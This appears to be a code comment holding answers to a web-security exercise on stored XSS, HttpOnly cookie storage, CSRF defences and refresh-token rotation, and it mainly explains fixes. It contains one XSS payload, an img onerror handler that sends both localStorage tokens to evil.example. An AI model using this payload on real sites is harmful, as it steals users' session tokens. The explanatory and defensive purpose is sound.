/*1. Which attack steals both tokens?

Stored cross-site scripting (XSS).

Comment renders user-written text with dangerouslySetInnerHTML, so an attacker's HTML is inserted into the page as real markup.
Both tokens are in localStorage, which any JavaScript running on the page can read.

Sample payload, posted as a comment:

html
<img src="x" onerror="fetch('https://evil.example/steal?a='+localStorage.getItem('accessToken')+'&r='+localStorage.getItem('refreshToken'))">

The image x fails to load, so the onerror handler runs in the context of my site. It reads both tokens and sends them to the attacker's server. The comment is saved and shown to every visitor, so each visitor who views it is compromised. A plain <script> tag wouldn't run when inserted this way, which is why attackers use event handlers like onerror.

Fix the root cause: render {comment.body} as text so React escapes it. If rich text is required, sanitize with DOMPurify, which removes dangerous tags and attributes. Add a strict CSP that blocks inline scripts and handlers, and restricts outgoing connections with connect-src.

2. Redesign token storage
Refresh token: set by the server in an HttpOnly; Secure; SameSite cookie, scoped with Path=/auth/refresh so it's only sent to the refresh endpoint. JavaScript can never read it.
Access token: short-lived (about 15 minutes), either in an HttpOnly cookie too, or kept in memory only and restored through the refresh endpoint after a page reload.
Login: /api/login sets the cookies with Set-Cookie and no longer returns tokens in the JSON body. The localStorage.setItem lines are removed.
js
// login.js — after redesign
await fetch("/api/login", {
  method: "POST",
  credentials: "include",          // browser stores the Set-Cookie headers
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify(credentials),
});
// no tokens in JS, nothing in localStorage

A caveat: HttpOnly stops XSS from reading the tokens, but injected code can still use the session by making requests from the page. So the XSS fix in Part 1 is still required.

3. The attack cookies enable, and how it's stopped

CSRF (cross-site request forgery). Browsers attach cookies automatically. Suppose the user is logged in to example.com, then visits malicious.com, which has a hidden form posting to example.com/transfer. The user's browser sends the request and attaches example.com's cookie, so the server thinks it's genuine.

How SameSite stops it: the attribute tells the browser whether to attach the cookie when a request is started by a different site.

Strict: the cookie is never sent on cross-site requests, even on a link click.
Lax: the cookie is sent only for top-level GET navigations, so a cross-site POST, PUT, or DELETE arrives without the session and is rejected.

How CSRF tokens stop it: the server gives the real page a secret random token, and the page sends it in a header or body with every state-changing request. The server rejects any request without a valid token. A malicious site can't read the token (same-origin policy) and can't guess it, so a forged request fails even if the cookie is attached.

CSRF tokens are the second layer for cases SameSite doesn't cover, like older browsers or SameSite=None. I'd also check the Origin header on sensitive actions, and never change state on GET requests.

4. What rotation and reuse detection add
Rotation: each time a refresh token is used, the server marks it as used and issues a new one. A stolen token therefore only works until the real user's next refresh.
Reuse detection: if a token that was already used is presented again, then two parties hold a copy, either a thief or a replay. The server treats it as theft, revokes the whole token family for that session, and forces a re-login.

Together they limit how long a stolen refresh token is useful and turn any replay into an alarm. One side effect to design for is that two parallel refreshes would send the same old token twice, so the client should share a single in-flight refresh promise to avoid false alarms.
*/